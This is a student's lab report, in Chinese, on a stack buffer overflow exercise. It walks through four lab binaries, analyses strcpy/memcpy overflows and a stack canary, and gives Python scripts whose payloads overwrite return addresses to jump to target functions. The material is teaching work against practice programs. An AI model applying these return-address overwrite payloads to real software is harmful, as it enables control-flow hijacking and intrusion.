# 栈溢出攻击实验

姓名：杨国睿  学号：2023202236

## 题目解决思路


### Problem 1: 

- **分析**：

阅读汇编代码，发现主函数在最后调用了函数 `func`，查看该函数汇编代码，发现这个函数调用了 `strcpy` 函数，后者可以进行缓冲区溢出攻击。要获得目标输出，我们需要让 `func` 函数返回时跳转调用 `func1` 函数。查看 `func` 函数可以知道缓冲区大小为 8 字节，加上栈上储存 `%rbp` 寄存器原地址的 8 字节，需要的填充长度为 16 字节。查看 `func1` 函数的起始地址为 `0x401216`, 小端储存为`\x16\x12\x40\x00\x00\x00\x00\x00` ，即可构造载荷。

- **Payload**：

```python
padding = b"A" * 16
func1_address = b"\x16\x12\x40\x00\x00\x00\x00\x00"
payload = padding+ func1_address
with open("ans.txt", "wb") as f:
    f.write(payload)
print("Payload written to ans.txt")
```

- **结果**：

![](.\imgs\img1.png)

### Problem 2:

- **分析**：

阅读汇编代码，发现主函数在最后调用了函数 `func`，查看该函数汇编代码，发现这个函数调用了 `memcpy` 函数，后者可以进行缓冲区溢出攻击。要获得目标输出，我们需要让 `func` 函数返回时跳转调用 `func2` 函数。阅读 `func2` 汇编代码，发现这个函数中有一个分支控制流，所以考虑直接跳转至输出正确结果的分支上，这样就可以规避该函数的参数检查。查看 `func` 函数可以知道缓冲区大小为 8 字节，加上栈上储存 `%rbp` 寄存器原地址的 8 字节，需要的填充长度为 16 字节。查看 `func2` 函数的输出正确结果的分支起始地址为 `0x40124c`，即可构造载荷。

- **Payload**：

```python
import struct
payload = b"A" * 16
payload += struct.pack('<Q', 0x40124c)
with open("ans2.txt", "wb") as f:
    f.write(payload)
print("Payload written to ans2.txt")
```

- **结果**：

![](.\imgs\img2.png)

### Problem 3: 

- **分析**

阅读汇编代码，发现主函数在最后调用了函数 `func`，查看该函数汇编代码，发现这个函数调用了 `memcpy` 函数，后者可以进行缓冲区溢出攻击。要获得目标输出，我们需要让 `func` 函数返回时跳转调用 `func1` 函数。阅读 `func1` 汇编代码，发现这个函数中有一个分支控制流，所以考虑直接跳转至输出正确结果的分支上，这样就可以规避该函数的参数检查。查看 `func` 函数可以知道缓冲区大小为 32 字节，这道题相比前两道题的特殊之处在于 `func1` 函数的分支中需要使用寄存器 `%rbp`，所以必须保证填充后 `%rbp` 中储存的地址在可读写的数据段，调试后我选择以地址 `0x403540` 进行填充。查看 `func1` 函数的输出正确结果的分支起始地址为 `0x40122b`，即可构造载荷。

- **Payload**：

```python
import struct
payload = b"A" * 32
payload += struct.pack('<Q', 0x403540)
payload += struct.pack('<Q', 0x40122b)
with open("ans3.txt", "wb") as f:
    f.write(payload)
print("Payload written to ans3.txt")
```

- **结果**：

![](.\imgs\img3.png)

### Problem 4: 

- **分析**：

`canary` 体现在函数开头从 `%fs:0x28` 加载 `canary` 值并存入栈帧底部，函数返回前检查该值是否被修改，若被修改则调用 `__stack_chk_fail` 终止程序。不过本题不需要用道栈溢出的知识，只需要读懂汇编代码即可，关键在于函数 `func` 接受的参数无符号值需要大于等于 0xfffffffe 才能进入循环，满足条件的值只有 -1 和 -2，测试后发现 -1 符合条件。

- **结果**：

![](.\imgs\img4.png)

## 参考资料
- Deepseek